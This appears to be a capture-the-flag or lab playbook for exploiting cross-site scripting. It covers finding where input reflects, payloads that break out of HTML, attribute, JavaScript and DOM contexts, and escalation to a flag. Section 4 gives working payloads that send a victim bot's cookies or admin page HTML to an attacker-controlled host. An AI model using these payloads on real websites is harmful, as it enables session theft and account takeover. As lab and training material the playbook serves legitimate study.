# Path: XSS and client-side

Use when: your input shows up in a page, **and** something can only be done by page JS (a
`grant()`/"share" helper) or by another user/bot who views your input. CWE-79 (352, 942).
Category: [07-xss-client-side](../07-xss-client-side/README.md).

## 1. First rule out SSTI
`zz{{7*7}}zz` → `zz49zz`? That's server-side → [ssti](ssti.md) (much better than XSS).

## 2. Where does the input land?
```bash
curl -s "$T/?q=ZZT123" | grep -c ZZT123
python scripts/xss/xss_reflect.py "$T/?q=FUZZ"                               # context + which chars survive
python scripts/xss/xss_reflect.py $T/comment --data "text=FUZZ" --then $T/    # stored: read it on another page
dalfox url "$T/?q=test"                                                       # standard tool (reflected)
dalfox url $T/comment -d "text=test" --trigger $T/                            # stored: post here, check there
```
| You see | Type | Go |
|---|---|---|
| in the response of the same request | reflected (xss1) | §3 |
| saved, shown later / to others | stored (xss2) | §3 |
| `grep` = 0 but visible in the browser | DOM (xss3): JS reads `location.search`/`hash` into `innerHTML` | [dom](../07-xss-client-side/dom.md) → find source → sink → §3 |
| `&lt;` everywhere, nothing raw | escaped here | other inputs, attributes, JS strings, file names, headers |

## 3. Break out of the context
| Lands in | Payload |
|---|---|
| HTML body | `<img src=x onerror=alert(1)>` / `<svg onload=alert(1)>` |
| attribute `value="…"` | `" autofocus onfocus=alert(1) x="` |
| JS string `'…'` | `';alert(1);//` or `</script><svg onload=alert(1)>` |
| `innerHTML` (DOM) | `<img src=x onerror=alert(1)>` (`<script>` doesn't run there) |
| `href`/`src` | `javascript:alert(1)` |
| `<script>` / `on*` / words filtered | [payloads](../07-xss-client-side/payloads.md) (case, `<svg/onload>`, encodings) |
`alert(1)` fires → §4.

## 4. Turn it into the flag
| The app has… | Do |
|---|---|
| a page JS helper that grants access (`grant()`, `share()`, sets a cookie, calls `/flag`) | `<img src=x onerror=grant()>` in your own browser → `/flag` (xss1–3) |
| "an admin/bot reviews / visits your link or post" | steal its cookie: `<img src=x onerror="fetch('http://YOU/?c='+document.cookie)">` + `python scripts/xss/catch_server.py --port 80` (or `python3 -m http.server 80`, webhook.site) → set the cookie → admin pages ([cookie-theft](../07-xss-client-side/cookie-theft.md)) |
| bot cookie is `HttpOnly` | make the bot fetch the admin page and send you the **HTML**: `fetch('/admin').then(r=>r.text()).then(t=>fetch('http://YOU/',{method:'POST',body:t}))` |
| admin action needs a POST (promote user, change email) | make the bot do it (XSS or CSRF page) → [csrf](../07-xss-client-side/csrf.md) |
| API returns `Access-Control-Allow-Origin: <your origin>` + credentials | read it cross-origin → [cors](../07-xss-client-side/cors.md) |
| lab egress only 80/443 | listen on 80/443 from your VPN IP |
